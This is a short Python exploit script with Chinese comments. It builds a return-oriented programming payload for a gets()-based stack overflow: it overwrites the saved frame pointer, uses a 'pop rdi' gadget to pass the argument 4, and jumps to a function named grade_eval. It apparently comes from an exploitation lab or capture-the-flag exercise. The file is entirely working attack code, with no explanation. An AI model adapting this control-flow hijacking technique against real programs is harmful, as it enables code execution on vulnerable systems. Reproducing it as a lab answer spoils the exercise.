import sys, struct
p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)
L = 0xa0  
pop_rdi    = 0x00000000004018a3  
grade_eval = 0x0000000000401677  

# 1. 构造 ROP 链（全长 128 字节）
rop_chain  = b"A" * 8             # 覆盖 saved rbp
rop_chain += p64(pop_rdi)         # pop rdi; ret
rop_chain += p64(4)               # 参数 4
rop_chain += p64(grade_eval)      # 目标函数
rop_chain  = rop_chain.ljust(128, b"B") 

# 2. 构造 gets 读取的总输入
payload  = rop_chain             
payload += b"C" * 128             
payload += p32(L)                
assert b'\n' not in payload

sys.stdout.buffer.write(payload + b'\n')